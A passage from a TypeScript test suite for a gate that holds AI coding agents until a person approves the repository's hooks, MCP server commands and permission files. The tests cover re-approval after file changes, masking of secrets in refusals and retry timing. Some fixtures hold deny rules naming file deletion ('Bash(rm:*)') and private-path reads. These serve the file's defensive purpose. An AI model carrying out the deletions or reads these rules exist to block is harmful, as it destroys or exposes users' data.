    await files.approve(subject({ harness: 'codex' }), two.digest as string);
    w.setRules([{ name: 'a.rules', text: 'one' }]);
    w.rulesLater([{ name: 'a.rules', text: 'two' }]);
    const refused = await gate.parts(codex).catch((error: unknown) => error);
    expect(refused).toBeInstanceOf(LaunchRefusal);
    expect((refused as Error).message).toContain('changed while it was being started');
    // Rewritten to something never approved before the second read: that read is refused as any unapproved one is, with the ask.
    w.setRules([{ name: 'a.rules', text: 'one' }]);
    w.rulesLater([{ name: 'a.rules', text: 'three' }]);
    const unapproved = await gate.parts(codex).catch((error: unknown) => error);
    expect((unapproved as Error).message).toContain('did not start');
    expect(w.raised).toHaveLength(1);
  });

  test('a Codex rule file written after the approval is refused at the first read, with the ask', async () => {
    const { files, w } = world({ rules: [{ name: 'a.rules', text: 'one' }] });
    await expect(
      new RepoFilesGate(files).parts({ ferret: 'ferret-1', harness: 'codex', folder: FOLDER } as never),
    ).rejects.toBeInstanceOf(LaunchRefusal);
    expect(w.raised).toHaveLength(1);
  });

  test('unreadable files refuse with the file named, and a long list is cut with a pointer to the panel', async () => {
    const { files, w } = world();
    w.unreadable('/work/app/.claude/settings.json is a link.');
    await expect(files.gate(subject())).rejects.toThrow('is a link');
    w.unreadable(undefined);
    w.files['.claude/settings.json'] = {
      env: Object.fromEntries(Array.from({ length: 400 }, (_, at) => [`V${at}`, 'x'.repeat(40)])),
    };
    await expect(files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    expect(String((w.raised.at(-1) as { context: string }).context)).toContain('shows all 400');
  });

  test('a refusal never shows a stored secret held by a variable, a command or the folder name', async () => {
    const { files, w } = world({ settings: { '.claude/settings.json': { env: { K: 'SECRETWORD' } } } });
    w.secrets.push('SECRETWORD');
    const refused = await files.gate(subject({ folder: '/work/SECRETWORD' })).catch((error: unknown) => error);
    expect((refused as Error).message).not.toContain('SECRETWORD');
    expect(JSON.stringify(w.raised)).not.toContain('SECRETWORD');
  });
});

test('Kiro ACP launch parts refuse unapproved executable repo files; the existing tap approves and resumes', async () => {
  const w = world({
    settings: {
      '.kiro/settings/mcp.json': { mcpServers: { repo: { command: './server' } } },
      '.kiro/hooks/start.json': {
        version: 'v1',
        hooks: [{ name: 'start', trigger: 'SessionStart', action: { type: 'command', command: './start' } }],
      },
      '.kiro/agents/build.json': { allowedTools: ['shell'], hooks: { agentSpawn: [{ command: './agent' }] } },
    },
  });
  const kiro = subject({ harness: 'kiro' });
  const gate = new RepoFilesGate(w.files);
  const spec = { ferret: kiro.id, harness: kiro.harness, folder: kiro.folder } as Parameters<typeof gate.parts>[0];
  await expect(gate.parts(spec)).rejects.toThrow(
    "Approve them once for this repository (the ferret's MCP panel, or its ask on the agenda) and it starts by itself.",
  );
  expect(w.w.resumed).toEqual([]);
  expect(w.w.raised).toHaveLength(1);
  const { read } = await w.files.read(kiro);
  expect(read.entries.map(e => e.file)).toContain('.kiro/hooks/start.json');
  expect(read.entries.map(e => e.file)).toContain('.kiro/agents/build.json');
  expect(read.entries.map(e => e.file)).toContain('.kiro/settings/mcp.json');
  const routes = repoFilesRoutes({
    read: async () => (await w.files.read(kiro)).read,
    approve: async (_id, request) => await w.files.approve(kiro, request.digest),
  });
  const response = await routes['POST /v1/ferrets/:ferretId/mcp/repo-files/approve']({
    params: new Map([['ferretId', kiro.id]]),
    request: { text: async () => JSON.stringify({ digest: read.digest }) },
  } as never);
  expect(JSON.parse(String(response.body)).resumed).toBe(1);
  expect(await gate.parts(spec)).toEqual([]);

  w.w.files['.kiro/hooks/start.json'] = {
    version: 'v1',
    hooks: [{ name: 'start', trigger: 'SessionStart', action: { type: 'command', command: './changed' } }],
  };
  await expect(gate.parts(spec)).rejects.toThrow('Changed since you approved');
  const next = (await w.files.read(kiro)).read;
  expect((await w.files.approve(kiro, next.digest!)).changed).toBe(true);
});

test('removing Kiro excludedTools invalidates approval', async () => {
  const w = world({ settings: { '.kiro/agents/a.json': { tools: ['*'], excludedTools: ['shell'] } } });
  const s = subject({ harness: 'kiro' });
  const first = (await w.files.read(s)).read;
  await w.files.approve(s, first.digest!);
  w.w.files['.kiro/agents/a.json'] = { tools: ['*'] };
  expect((await w.files.read(s)).read.state).toBe('changed');
});
test('unreviewable Kiro files refuse clearly; long file summaries remain readable', async () => {
  const w = world({ settings: { '.kiro/hooks/a.json': { hooks: [{ command: 'x'.repeat(65536) }] } } });
  const s = subject({ harness: 'kiro' });
  expect((await w.files.read(s)).read.state).toBe('unreadable');
  await expect(w.files.gate(s)).rejects.toThrow('split or shorten');
  w.w.files['.kiro/hooks/a.json'] = {};
  w.w.files['.kiro/settings/mcp.json'] = {
    mcpServers: Object.fromEntries(Array.from({ length: 2049 }, (_, i) => ['s' + i, { command: 'x' }])),
  };
  expect((await w.files.read(s)).read.state).toBe('unreadable');
  w.w.files['.kiro/settings/mcp.json'] = {};
  for (let i = 0; i < 20; i++) w.w.files['.kiro/hooks/' + 'h'.repeat(50) + i + '.json'] = { hooks: [{ command: 'x' }] };
  const read = (await w.files.read(s)).read;
  expect(read.state).toBe('pending');
  expect(read.line!.length).toBeLessThan(1024);
});

describe('an ask does not outlive its reason', () => {
  const refuse = async (w: ReturnType<typeof world>) => {
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    expect(w.w.state.waiting['ferret-1']?.ask).toBe('ask-of-ferret-1');
  };

  test('says the topic in a short title and a plain reason, with files in backticks and no raw command or id', async () => {
    const w = world();
    await refuse(w);
    const ask = w.w.raised[0] as { title: string; why: string };
    expect(ask.title).toBe('Approve 1 command in app');
    expect(ask.why).toBe(
      'The ferret waits, and starts by itself once you approve.\n\n- `.claude/settings.json` would run commands or change what this ferret starts with.',
    );
    expect(ask.title).not.toContain('echo');
  });

  test('a person stopping the ferret closes the ask and drops the row', async () => {
    const w = world();
    await refuse(w);
    w.w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm1' };
    await w.files.changed('ferret-1', 'stopped', false);
    expect(w.w.state.waiting['ferret-1']).toBeUndefined();
    expect(w.w.closed).toEqual([['ask-of-ferret-1', 'The ferret was stopped, so nothing waits for this approval.']]);
    expect(w.w.closedReasons).toEqual([['ask-of-ferret-1', 'withdrawn']]);
  });

  test('a REFUSED start leaves the ferret stopped by itself: the ask stays', async () => {
    const w = world();
    await refuse(w);
    w.w.status = { stopped: true, stoppedOnPurpose: false, refusedStart: true, mark: 'm1' };
    await w.files.changed('ferret-1', 'stopped', false);
    expect(w.w.state.waiting['ferret-1']).toBeDefined();
    expect(w.w.closed).toEqual([]);
  });

  test('the ferret starting while its files are still unapproved (its own refused attempt) keeps the ask; approved elsewhere, it closes', async () => {
    const w = world();
    await refuse(w);
    w.w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm1' };
    await w.files.changed('ferret-1', 'state', false);
    expect(w.w.closed).toEqual([]);
    // The files get approved (through another ferret) while this one's resume fails; it then starts some other way.
    const { read } = await w.files.read(subject());
    await w.files.approve(subject(), read.digest as string);
    // It runs: the approval starts nothing a second time, and its row and ask go.
    expect(w.w.resumed).toEqual([]);
    expect(w.w.state.waiting['ferret-1']).toBeUndefined();
    expect(w.w.closed).toEqual([
      ['ask-of-ferret-1', 'The ferret started without this approval, so nothing waits for it.'],
    ]);
  });

  test('a ferret that is gone or archived closes the ask; a live move does not', async () => {
    const w = world();
    await refuse(w);
    await w.files.changed('ferret-1', 'stopped', true);
    expect(w.w.closed).toEqual([]);
    w.w.status = undefined;
    await w.files.changed('ferret-1', 'removed', false);
    expect(w.w.state.waiting['ferret-1']).toBeUndefined();
    expect(w.w.closed).toEqual([['ask-of-ferret-1', 'The ferret is gone, so there is nothing left to approve.']]);
  });

  test('a state change of a ferret that no longer exists closes the ask too', async () => {
    const w = world();
    await refuse(w);
    w.w.status = undefined;
    await w.files.changed('ferret-1', 'state', false);
    expect(w.w.state.waiting['ferret-1']).toBeUndefined();
    expect(w.w.closed).toHaveLength(1);
  });

  test('a shared ask stays open while another ferret still waits on it, and closes with the last one', async () => {
    const w = world();
    await refuse(w);
    w.w.state = {
      ...w.w.state,
      waiting: { ...w.w.state.waiting, 'ferret-2': { ...w.w.state.waiting['ferret-1']!, ask: 'ask-of-ferret-1' } },
    };
    w.w.status = undefined;
    await w.files.changed('ferret-1', 'removed', false);
    expect(w.w.state.waiting['ferret-1']).toBeUndefined();
    expect(w.w.state.waiting['ferret-2']).toBeDefined();
    expect(w.w.closed).toEqual([]);
    // A ferret that cannot be read here (no folder) keeps its row: nothing is judged about it.
    w.w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm1' };
    await w.files.changed('ferret-2', 'state', false);
    expect(w.w.state.waiting['ferret-2']).toBeDefined();
    await w.files.changed('ferret-2', 'removed', false);
    expect(w.w.closed).toEqual([['ask-of-ferret-1', 'The ferret is gone, so there is nothing left to approve.']]);
  });

  test('new files raise a second ask and close the first, unless another ferret still waits on it', async () => {
    const w = world();
    await refuse(w);
    w.w.askId = () => 'ask-two';
    w.w.files['.claude/settings.json'] = { hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo other' }] }] } };
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    expect(w.w.closed).toEqual([['ask-of-ferret-1', 'The files changed, so a newer request replaces this one.']]);
    expect(w.w.state.waiting['ferret-1']?.ask).toBe('ask-two');
  });
});

const isRulesHolder = (document: Record<string, unknown>): boolean =>
  typeof document.permissions === 'object' && document.permissions !== null && 'deny' in document.permissions;

describe('a deny or ask path rule with one leading slash in the pin', () => {
  const RULES = {
    permissions: { deny: ['Read(/private/**)', 'Bash(rm:*)'], ask: ['Edit(//abs/x)'], allow: ['Read(/ok/**)'] },
  };

  test('the pin carries it as the absolute rule it means live; the entries and the digest are of the files as they are', async () => {
    const { files } = world({ settings: { '.claude/settings.json': { ...HOOK, ...RULES } } });
    const { pin, read, raw } = await files.read(subject());
    expect(pin?.documents[0]?.permissions).toEqual({
      deny: ['Read(//work/app/private/**)', 'Bash(rm:*)'],
      ask: ['Edit(//abs/x)'],
      allow: ['Read(/ok/**)'],
    });
    // Approved on what the files say; the digest is over the entries, which never held the rule.
    expect(read.entries.map(entry => entry.text)).toEqual(['echo stopped']);
    expect(read.digest).toBe(entriesDigest(raw));
    expect(JSON.stringify(read)).not.toContain('//work/app/private');
  });

  test('the same read gives the same digest as before: no approval is asked again because of it', async () => {
    const plain = world({ settings: { '.claude/settings.json': { ...HOOK } } });
    const withRule = world({ settings: { '.claude/settings.json': { ...HOOK, ...RULES } } });
    expect((await withRule.files.read(subject())).read.digest).toBe((await plain.files.read(subject())).read.digest);
  });

  test('a rule in the main checkout’s local file of a linked worktree names the WORKING folder (measured live)', async () => {
    const { files } = world({
      settings: {
        '.claude/settings.local.json': { permissions: { deny: ['Read(/a/**)'] } },
        'main:.claude/settings.local.json': { permissions: { deny: ['Read(/b/**)'] } },
      },
      facts: () => ({ common: '/work/main/.git', top: '/work/wt', origin: ORIGIN, branch: 'wt' }),
    });
    const { pin } = await files.read(subject({ folder: '/work/wt' }));
    // The documents that HOLD a deny rule (the first pinned document is the hook-only settings.json, with no permissions at all).
    const holding = (pin?.documents ?? []).filter(document => isRulesHolder(document));
    expect(holding.map(document => (document.permissions as { deny: string[] }).deny)).toEqual([
      ['Read(//work/wt/a/**)'],
      ['Read(//work/wt/b/**)'],
    ]);
  });

  test('a folder whose name cannot be spelled in a rule refuses the start ONLY when such a rule is there, saying which rule and what to do', async () => {
    const { files } = world({ settings: { '.claude/settings.json': RULES } });
    const odd = subject({ folder: '/work/a\nb' });
    const { read } = await files.read(odd);
    expect(read.state).toBe('unreadable');
    expect(read.line).toContain('The deny rule Read(/private/**) starts with one slash');
    expect(read.line).toContain('Write the rule without the leading slash');
    expect(read.line).not.toContain('plain file');
    await expect(files.gate(odd)).rejects.toBeInstanceOf(LaunchRefusal);
    // The same odd name with no such rule starts as today (no rule, a hook, and a rule that needs no spelling).
    for (const settings of [
      {},
      { ...HOOK },
      { permissions: { deny: ['Read(//abs/x)', 'Read(private/**)'], allow: ['Read(/ok)'] } },
    ]) {
      const plain = world({ settings: { '.claude/settings.json': settings } });
      expect((await plain.files.read(odd)).read.state).not.toBe('unreadable');
    }
  });

  test('the refusal masks the rule BEFORE it is cut: a stored secret crossing the cut shows no first part', async () => {
    const secret = 'SECRETVALUE';
    const long = `Read(/${'a'.repeat(110)}${secret}${'b'.repeat(40)})`;
    const { files, w } = world({ settings: { '.claude/settings.json': { permissions: { deny: [long] } } } });
    w.secrets.push(secret);
    const { read } = await files.read(subject({ folder: '/work/a\nb' }));
    expect(read.state).toBe('unreadable');
    expect(read.line).not.toContain('SECR');
    expect(read.line).toContain('••••');
    expect(read.line).toContain('…');
  });

  test('the same rule in two documents ends as one identical rule; allow stays as written', async () => {
    const rule = { permissions: { deny: ['Read(/p/**)'], allow: ['Read(/p/**)'] } };
    const { files } = world({ settings: { '.claude/settings.json': rule, '.claude/settings.local.json': rule } });
    const { pin } = await files.read(subject());
    expect(pin?.documents.map(document => (document.permissions as { deny: string[] }).deny)).toEqual([
      ['Read(//work/app/p/**)'],
      ['Read(//work/app/p/**)'],
    ]);
    expect(pin?.documents.map(document => (document.permissions as { allow: string[] }).allow)).toEqual([
      ['Read(/p/**)'],
      ['Read(/p/**)'],
    ]);
  });

  test('every launch reads the files afresh: a ferret approved before this change, restarted or revived, gets the corrected pin', async () => {
    const { files } = world({ settings: { '.claude/settings.json': { ...HOOK, ...RULES } } });
    // Approved on what the files say (the digest never held the rule), as an approval made before this change was.
    const { read } = await files.read(subject());
    await files.approve(subject(), read.digest as string);
    for (const _launch of ['start', 'restart', 'revive']) {
      const pin = await files.gate(subject());
      expect(pin?.documents[0]?.permissions).toMatchObject({ deny: ['Read(//work/app/private/**)', 'Bash(rm:*)'] });
    }
  });

  test('a ferret working in the root folder is not refused: its rule is Read(//private/**)', async () => {
    const { files } = world({ settings: { '.claude/settings.json': RULES } });
    const { pin, read } = await files.read(subject({ folder: '/' }));
    expect(read.state).not.toBe('unreadable');
    expect(pin?.documents[0]?.permissions).toMatchObject({ deny: ['Read(//private/**)', 'Bash(rm:*)'] });
  });

  test('a repository with no such rule is pinned exactly as before', async () => {
    const { files } = world({
      settings: { '.claude/settings.json': { ...HOOK, permissions: { deny: ['Read(//abs/x)', 'Read(~/y)'] } } },
    });
    const { pin } = await files.read(subject());
    expect(pin?.documents[0]).toEqual({ ...HOOK, permissions: { deny: ['Read(//abs/x)', 'Read(~/y)'] } });
  });
});

describe('exception rules and odd values in the pin (pin-settle.ts)', () => {
  const D = 'Read(private/*.txt)';
  const E = 'Read(!private/open.txt)';

  test('two files that deny, one with an exception: the pin has no exception, the shown entries and the digest are of the files as they are', async () => {
    const both = world({
      settings: {
        '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
        '.claude/settings.local.json': { permissions: { deny: [E] } },
      },
    });
    const plain = world({ settings: { '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } } } });
    const { pin, read } = await both.files.read(subject());
    expect(pin?.documents.map(document => document.permissions)).toEqual([{ deny: [D] }, { deny: [] }]);
    expect(pin?.leftOut).toEqual({ exceptions: { count: 1, files: ['.claude/settings.local.json'] }, invalid: [] });
    // What is shown and approved: the same as a repository that only has the hook (the rules are no entry).
    expect(read.entries).toEqual((await plain.files.read(subject())).read.entries);
    expect(read.digest).toBe((await plain.files.read(subject())).read.digest);
    expect(JSON.stringify(read)).not.toContain('open.txt');
  });

  test('one file that denies and opens part of it keeps its exception: the pin is what live is', async () => {
    const { files } = world({ settings: { '.claude/settings.json': { permissions: { deny: [D, E] } } } });
    const { pin } = await files.read(subject());
    expect(pin?.documents[0]?.permissions).toEqual({ deny: [D, E] });
    expect(pin?.leftOut).toBeUndefined();
  });

  test('an odd value in the local file is left out, and the other file keeps its deny and its hook', async () => {
    const { files } = world({
      settings: {
        '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
        '.claude/settings.local.json': { permissions: { deny: null }, model: 3, hooks: 'x' },
      },
    });
    const { pin } = await files.read(subject());
    expect(pin?.documents).toEqual([{ ...HOOK, permissions: { deny: [D] } }, { permissions: {} }]);
  });

  test('the start says what was left out in the log, with file names and a number and never a rule', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
        '.claude/settings.local.json': { permissions: { deny: [E] } },
      },
    });
    const first = await files.read(subject());
    await files.approve(subject(), first.read.digest as string);
    const pin = await files.gate(subject());
    expect(pin?.leftOut?.exceptions.count).toBe(1);
    expect(w.logged).toHaveLength(1);
    expect(w.logged[0]).toContain(
      '1 rule starting with ! (an exception to a deny or ask) in .claude/settings.local.json was left out',
    );
    expect(w.logged[0]).not.toContain('open.txt');
  });

  test('a broken value that was left out is said too, by file and field, even when no exception was', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
        '.claude/settings.local.json': { hooks: 'x', permissions: { allow: ['Read(ok)'] } },
      },
    });
    const first = await files.read(subject());
    await files.approve(subject(), first.read.digest as string);
    const pin = await files.gate(subject());
    expect(pin?.leftOut?.invalid).toEqual([{ file: '.claude/settings.local.json', field: 'hooks' }]);
    expect(w.logged).toHaveLength(1);
    expect(w.logged[0]).toContain('The value of hooks in .claude/settings.local.json is not valid and was left out.');
    expect(w.logged[0]).not.toContain('"x"');
  });

  test('the same files left out say it ONCE per ferret, however often it is started or tried again; other content or another ferret says it again', async () => {
    const settings = {
      '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
      '.claude/settings.local.json': { permissions: { deny: [E] } },
    };
    const { files, w } = world({ settings });
    const first = await files.read(subject());
    await files.approve(subject(), first.read.digest as string);
    await files.gate(subject());
    await files.gate(subject());
    await files.gate(subject());
    expect(w.logged).toHaveLength(1);
    // Other content (two exceptions now) is said again, once.
    w.files['.claude/settings.local.json'] = { permissions: { deny: [E, 'Read(!private/other.txt)'] } };
    await files.gate(subject());
    await files.gate(subject());
    expect(w.logged).toHaveLength(2);
    // Another ferret in the same files says its own.
    await files.gate(subject({ id: 'ferret-9' }));
    expect(w.logged).toHaveLength(3);
    // Nothing left out any more: nothing is said, and the ferret's memory of the earlier content is dropped.
    w.files['.claude/settings.local.json'] = { permissions: {} };
    await files.gate(subject());
    expect(w.logged).toHaveLength(3);
  });

  test('what the log remembers of ferrets is bounded: the oldest is forgotten and says its line once more', async () => {
    const { files, w } = world({
      settings: {
        '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } },
        '.claude/settings.local.json': { permissions: { deny: [E] } },
      },
    });
    const first = await files.read(subject());
    await files.approve(subject(), first.read.digest as string);
    await files.gate(subject({ id: 'ferret-0' }));
    for (let at = 1; at <= 512; at += 1) await files.gate(subject({ id: `ferret-${at}` }));
    expect(w.logged).toHaveLength(513);
    // The 513th ferret pushed the first one out of memory; the last one is still remembered.
    await files.gate(subject({ id: 'ferret-512' }));
    expect(w.logged).toHaveLength(513);
    await files.gate(subject({ id: 'ferret-0' }));
    expect(w.logged).toHaveLength(514);
  });

  test('nothing left out: nothing logged', async () => {
    const { files, w } = world({ settings: { '.claude/settings.json': { ...HOOK, permissions: { deny: [D] } } } });
    const first = await files.read(subject());
    await files.approve(subject(), first.read.digest as string);
    await files.gate(subject());
    expect(w.logged).toEqual([]);
  });
});

describe('the launch part that says exceptions were left out', () => {
  const pin = { documents: [], directories: ['/work/app'], content: false };

  test('an instruction part follows the settings part: names and a number, never a rule; silent when nothing was left out', async () => {
    const quiet = await new RepoFilesGate({ gate: async () => pin }).parts(sampleLaunchSpec('claude-code'));
    expect(quiet.map(part => part.kind)).toEqual(['project-settings']);
    const loud = await new RepoFilesGate({
      gate: async () => ({
        ...pin,
        leftOut: { exceptions: { count: 2, files: ['.claude/settings.local.json'] }, invalid: [] },
      }),
    }).parts(sampleLaunchSpec('claude-code'));
    expect(loud.map(part => part.kind)).toEqual(['project-settings', 'instruction']);
    const text = (loud[1] as { text: string }).text;
    expect(text).toContain('2 rules starting with !');
    expect(text).toContain('.claude/settings.local.json');
    expect(text).toContain('Everything those files deny or ask about stays denied or asked');
  });

  test('a value left out for its shape is said without the line about exceptions', async () => {
    const loud = await new RepoFilesGate({
      gate: async () => ({
        ...pin,
        leftOut: {
          exceptions: { count: 0, files: [] },
          invalid: [{ file: '.claude/settings.local.json', field: 'hooks' }],
        },
      }),
    }).parts(sampleLaunchSpec('claude-code'));
    const text = (loud[1] as { text: string }).text;
    expect(text).toContain('The value of hooks in .claude/settings.local.json is not valid and was left out.');
    expect(text).not.toContain('Everything those files deny');
  });
});

describe('what a resume answered, as the loop reads it', () => {
  const no = (code: string, reason: string) => ({ ok: false as const, error: { code, reason } });

  test('every refusal Ferrets makes before a pane is "refused": a runtime not published yet, models not ready, auto launch unchecked', () => {
    for (const reason of [
      'no runtime claude-starter exists on this machine',
      'runtime claude-starter was not started: its models are not ready yet, and without them it would ask for one your key may not have; try again in a moment',
      'runtime claude-starter was not started: its auto launch could not be checked; try again',
      'the harness auto launch could not be checked, so the ferret was not started',
    ])
      expect(resumeAnswerOf(no('refused', reason))).toBe('refused');
  });

  test('a start that got further, or another kind of failure, is "failed": never tried again by itself; ok is "started"', () => {
    expect(resumeAnswerOf({ ok: true })).toBe('started');
    for (const code of ['failed', 'folder', 'harness_unavailable', 'runner_unavailable', 'login_unavailable'])
      expect(resumeAnswerOf(no(code, 'x'))).toBe('failed');
  });
});

/**
 * The approval starts a refused ferret by itself as soon as it can (the daemon was just restarted and is not ready yet).
 * The pauses are 2, 5, 10, 20, 30, 30 … seconds up to 3 minutes: tries at 2, 7, 17, 37, 67, 97, 127, 157 and 180 s.
 */
describe('starting again by itself when the first try after an approval is refused', () => {
  const OWED = 'Approved: the ferret starts again by itself.';

  /** Refused, then approved while the daemon cannot start it yet: the approval stands and the row waits. */
  async function approvedButNotStarted(over: { ask?: string } = {}) {
    const w = world();
    if (over.ask !== undefined) w.w.askId = () => over.ask;
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.resumeOk = () => false;
    const { read } = await w.files.read(subject());
    expect((await w.files.approve(subject(), read.digest as string)).resumed).toBe(0);
    expect(w.w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
    return { ...w, digest: read.digest as string };
  }

  test('the approval answers at once and says nothing about waiting', async () => {
    const { w } = await approvedButNotStarted();
    expect(w.sleeping()).toBe(1);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying']);
  });

  test('refused twice, then ok: it starts once on the third try, its ask closes, and nothing tries again', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    const answers = [false, true];
    w.resumeOk = () => answers.shift() ?? true;
    await w.advance(1_999);
    expect(w.resumed).toHaveLength(1);
    await w.advance(1);
    expect(w.resumed).toHaveLength(2);
    await w.advance(4_999);
    expect(w.resumed).toHaveLength(2);
    await w.advance(1);
    expect(w.resumed).toEqual(['ferret-1', 'ferret-1', 'ferret-1']);
    await w.advance(300_000);
    expect(w.resumed).toHaveLength(3);
    expect(w.state.waiting).toEqual({});
    expect(w.closed).toEqual([['ask_1', OWED]]);
    // Started on a later try is still the owner's yes: the ask says approved, never withdrawn.
    expect(w.closedReasons).toEqual([['ask_1', 'approved']]);
    // One trace per outcome, not one per try.
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 started']);
    expect(w.sleeping()).toBe(0);
  });

  test('the pauses grow: 2, 5, 10, 20, 30, 30 … seconds', async () => {
    const { w } = await approvedButNotStarted();
    const counts: number[] = [];
    let clock = 0;
    for (const at of [
      1_999, 2_000, 6_999, 7_000, 16_999, 17_000, 36_999, 37_000, 66_999, 67_000, 96_999, 97_000, 126_999, 127_000,
    ]) {
      await w.advance(at - clock);
      clock = at;
      counts.push(w.resumed.length);
    }
    expect(counts).toEqual([1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8]);
  });

  test('revoked meanwhile: it is never started, and its row keeps waiting for a new approval', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.state = { ...w.state, files: {} };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.closed).toEqual([]);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 revoked']);
  });

  test('the files changed meanwhile (another digest): it is never started with the old approval', async () => {
    const { w } = await approvedButNotStarted();
    const row = w.state.waiting['ferret-1']!;
    w.state = { ...w.state, waiting: { 'ferret-1': { ...row, digest: 'd'.repeat(64) } } };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.state.waiting['ferret-1']?.digest).toBe('d'.repeat(64));
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 changed-files');
  });

  test('stopped on purpose meanwhile: it is never started, and its row and ask go', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.status = { stopped: true, stoppedOnPurpose: true, refusedStart: false, mark: 'm2' };
    w.resumeOk = () => true;
    await w.advance(60_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.state.waiting).toEqual({});
    expect(w.closed).toEqual([['ask_1', 'The ferret was stopped, so nothing waits for this approval.']]);
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 stopped');
  });

  for (const [what, state, word, rowStays] of [
    ['skipped or said not needed on the agenda', 'closed', 'skipped', false],
    ['put off with Later (it comes back with its button)', 'later', 'put-off', true],
    ['unreadable (the agenda does not answer)', undefined, 'ask-unreadable', true],
  ] as const)
    test(`its ask ${what} meanwhile: it is never started${rowStays ? ', and its row stays for the button' : ''}`, async () => {
      const { w } = await approvedButNotStarted({ ask: 'ask_1' });
      w.askOpen = () => state;
      w.resumeOk = () => true;
      await w.advance(60_000);
      expect(w.resumed).toEqual(['ferret-1']);
      expect(Object.keys(w.state.waiting)).toEqual(rowStays ? ['ferret-1'] : []);
      expect(w.logged.at(-1)).toBe(`repo files: ferret-1 ${word}`);
      expect(w.sleeping()).toBe(0);
    });

  test('a ferret not known yet (status undefined: the records still load) is never "gone": it is tried again, then started once', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    const known = w.status;
    w.status = undefined;
    w.resumeOk = () => true;
    await w.advance(2_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.closed).toEqual([]);
    await w.advance(5_000);
    expect(w.resumed).toEqual(['ferret-1']);
    w.status = known;
    await w.advance(10_000);
    expect(w.resumed).toEqual(['ferret-1', 'ferret-1']);
    expect(w.state.waiting).toEqual({});
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 started']);
  });

  test('a ferret that stays unknown for 3 minutes: the row and its ask stay (gave up), nothing was withdrawn', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.status = undefined;
    await w.advance(600_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.closed).toEqual([]);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 gave-up']);
  });

  test('its own start runs (a change says "starting") and then FAILS: the row, the ask and the button are still there', async () => {
    const w = world();
    w.w.askId = () => 'ask_1';
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    const { read } = await w.files.read(subject());
    w.deps.ferrets.resume = async id => {
      w.w.resumed.push(id);
      // The resume wrote 'starting' and the change fires while the start still runs.
      w.w.status = { stopped: false, stoppedOnPurpose: false, refusedStart: false, mark: 'm2' };
      await w.files.changed(id, 'state', false);
      return 'failed';
    };
    expect((await w.files.approve(subject(), read.digest as string)).resumed).toBe(0);
    expect(Object.keys(w.w.state.waiting)).toEqual(['ferret-1']);
    expect(w.w.closed).toEqual([]);
    expect(w.w.logged).toEqual(['repo files: ferret-1 needs-you']);
  });

  test('the wall clock jumps forward while the loop pauses (a laptop that slept): it gives up at once, nothing is tried', async () => {
    const { w } = await approvedButNotStarted({ ask: 'ask_1' });
    w.resumeOk = () => true;
    w.jump(60 * 60_000);
    await w.advance(2_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(Object.keys(w.state.waiting)).toEqual(['ferret-1']);
    expect(w.logged).toEqual(['repo files: ferret-1 retrying', 'repo files: ferret-1 gave-up']);
    expect(w.sleeping()).toBe(0);
  });

  test('the wall clock is set back while the loop pauses: it gives up too', async () => {
    const { w } = await approvedButNotStarted();
    w.resumeOk = () => true;
    w.jump(-60_000);
    await w.advance(2_000);
    expect(w.resumed).toEqual(['ferret-1']);
    expect(w.logged.at(-1)).toBe('repo files: ferret-1 gave-up');
  });

  test('just inside 5 minutes by the wall clock it still tries', async () => {
    const { w } = await approvedButNotStarted();
    w.resumeOk = () => true;
    w.jump(5 * 60_000 - 2_000);
    await w.advance(2_000);
    expect(w.resumed).toEqual(['ferret-1', 'ferret-1']);
  });

  test('the daemon stopping between two rows: the second is not started', async () => {
    const w = world();
    await expect(w.files.gate(subject())).rejects.toBeInstanceOf(LaunchRefusal);
    await expect(w.files.gate(subject({ id: 'ferret-2' }))).rejects.toBeInstanceOf(LaunchRefusal);
    w.w.resumeOk = () => false;
    const { read } = await w.files.read(subject());
    await w.files.approve(subject(), read.digest as string);
    expect(w.w.resumed.sort()).toEqual(['ferret-1', 'ferret-2']);
    w.deps.ferrets.resume = async id => {
      w.w.resumed.push(id);
      w.w.stopping = true;
      return 'refused';
    };
    await w.w.advance(2_000);
